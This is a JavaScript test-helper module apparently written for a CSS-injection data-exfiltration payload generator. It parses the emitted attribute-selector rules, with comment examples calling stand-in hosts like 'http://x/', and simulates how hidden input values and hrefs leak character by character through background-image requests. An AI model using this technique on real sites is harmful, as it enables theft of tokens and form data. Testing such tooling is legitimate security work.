'use strict';

const { generateCSS, ANCHOR_LENGTH, probePlan, anchorProbes, windowProbes } = require('../public/payload');

// Seeded PRNG so random runs are reproducible. Override with FRAG_SEED=<n>.
const SEED = process.env.FRAG_SEED ? Number(process.env.FRAG_SEED) : 0xf7a9;

function rng(seed = SEED) {
  let a = seed >>> 0;
  const next = () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  next.int = (min, max) => min + Math.floor(next() * (max - min + 1));
  next.chars = (alphabet, n) => Array.from({ length: n }, () => alphabet[Math.floor(next() * alphabet.length)]).join('');
  next.hex = n => next.chars('0123456789abcdef', n);
  next.pick = arr => arr[Math.floor(next() * arr.length)];
  next.shuffle = arr => {
    const a = [...arr];
    for (let i = a.length - 1; i > 0; i--) {
      const j = Math.floor(next() * (i + 1));
      [a[i], a[j]] = [a[j], a[i]];
    }
    return a;
  };
  return next;
}

function grams(s, k) {
  const out = new Set();
  for (let i = 0; i + k <= s.length; i++) out.add(s.substring(i, i + k));
  return out;
}

// Parse the rules generateCSS() emits, e.g.
//   &[href*=abc]{--a:url(http://x/abc),}              anchor
//   &[value^=a]+*{--s0-:url(http://x/s/0a),}          hidden input, sibling host
//   html:has(&[value*=abc]){--a:url(http://x/abc),}   hidden input, :has() host
//   &:is([href*=abc i],[href*="0b/"i]){--b:url(http://x/g/2x),}   a group
// Each becomes { tests: [{ attr, op, value, ci }], prop, path, t, c }, where t is
// the kind of request ('w' for a window) and c what it says.
const TEST = /\[([\w-]+)([\^*$]?=)(?:"((?:[^"\\]|\\.)*)"(i)?|((?:[\w-]|\\[^\n\r\f])+)( i)?)\]/g;
const unescapeCSS = v => v.replace(/\\(?:([\da-fA-F]{1,6})[\t\n\f\r ]?|([^\n\r\f]))/g,
  (_, hex, c) => (hex ? String.fromCodePoint(parseInt(hex, 16)) : c));

function parsePayload(css) {
  const rules = [];
  let from = css.search(/\{(?:html:has\()?&/) + 1;
  for (const m of css.matchAll(/\{--([\w-]+):url\((?:https?:)?\/\/[^/)]+\/([^)]*)\),\}/g)) {
    const selector = css.slice(from, m.index);
    from = m.index + m[0].length;
    const tests = [...selector.matchAll(TEST)].map(([, attr, op, quoted, qi, bare, bi]) =>
      ({ attr, op, value: unescapeCSS(bare ?? quoted), ci: Boolean(qi || bi) }));
    // Nothing but the tests, in one of the shapes above: every rule is anchored
    // to the target element by its "&".
    const shape = selector.replace(TEST, '').replace(/,/g, '');
    if (!tests.length || !/^(?:&(?::is\(\))?(?:\+\*)?|html:has\(&(?::is\(\))?\))$/.test(shape)) {
      throw new Error(`unexpected selector: ${selector.slice(0, 200)}`);
    }
    rules.push({ index: rules.length, tests, prop: m[1], ...request(m[2]) });
  }
  return rules;
}

function request(path) {
  const [, t = 'w', c] = path.match(/^(?:([segtr])\/)?(.+)$/);
  return { path, t, c: decodeURIComponent(c) };
}

// What the server would have collected from these request paths. An anchor's
// chars are leaked one by one ("0a", "1b").
function leaksFrom(paths) {
  const by = { s: [], e: [], t: [], r: [], g: [], w: [] };
  for (const path of paths) {
    const { t, c } = request(path);
    by[t].push(c);
  }
  const pairs = chars => chars.filter(c => c[0] === '0')
    .flatMap(a => chars.filter(c => c[0] === '1').map(b => a.slice(1) + b.slice(1)));
  return {
    starts: pairs(by.s),
    ends: by.t.length ? by.t : pairs(by.e),
    runStarts: by.r.length ? by.r : undefined,
    base: by.w,
    groups: by.g.map(id => parseInt(id, 36)),
  };
}

// What the browser would request for an element whose attribute holds
// `attrValue`: every custom property takes the value of the last matching rule
// (all rules share the same specificity), and each property set to a url()
// becomes one background-image request. Case-insensitive tests are matched
// against the lowercased value (the payload's values are already lowercase).
function leak(rules, attrValue) {
  if (!rules.byNeedle) {
    rules.byNeedle = new Map();
    rules.lengths = new Set();
    for (const r of rules) {
      for (const { op, value, ci } of r.tests) {
        const key = (ci ? 'i' : '') + op + (ci ? value.toLowerCase() : value);
        if (!rules.byNeedle.has(key)) rules.byNeedle.set(key, []);
        rules.byNeedle.get(key).push(r);
        rules.lengths.add(value.length);
      }
    }
  }
  const matched = [];
  const add = key => matched.push(...(rules.byNeedle.get(key) || []));
  const lower = attrValue.toLowerCase();
  for (const n of rules.lengths) {
    // Case-sensitive keys against the value, case-insensitive ones lowercased.
    for (const [prefix, v] of [['', attrValue], ['i', lower]]) {
      if (v.length < n) continue;
      add(prefix + '^=' + v.slice(0, n));
      add(prefix + '$=' + v.slice(-n));
      for (const s of grams(v, n)) add(prefix + '*=' + s);
    }
  }
  const winners = new Map();
  for (const r of [...new Set(matched)].sort((a, b) => a.index - b.index)) winners.set(r.prop, r);
  const requests = [...winners.values()].map(({ t, c, path }) => ({ t, c, path }));
  return { requests, data: leaksFrom(requests.map(q => q.path)) };
}

// How many probe rules a config's payload has.
function ruleCount(config) {
  const plan = probePlan(config);
  return anchorProbes(plan.cs, 's', c => [c]).length * 2 + windowProbes(plan).length;
}

function payloadRules(config, server = 'http://frag.test') {
  const rules = parsePayload(generateCSS(config, server));
  const expected = ruleCount(config);
  if (rules.length !== expected) throw new Error(`expected ${expected} rules, parsed ${rules.length}`);
  return rules;
}

module.exports = { SEED, ANCHOR_LENGTH, rng, grams, parsePayload, leaksFrom, leak, ruleCount, payloadRules };
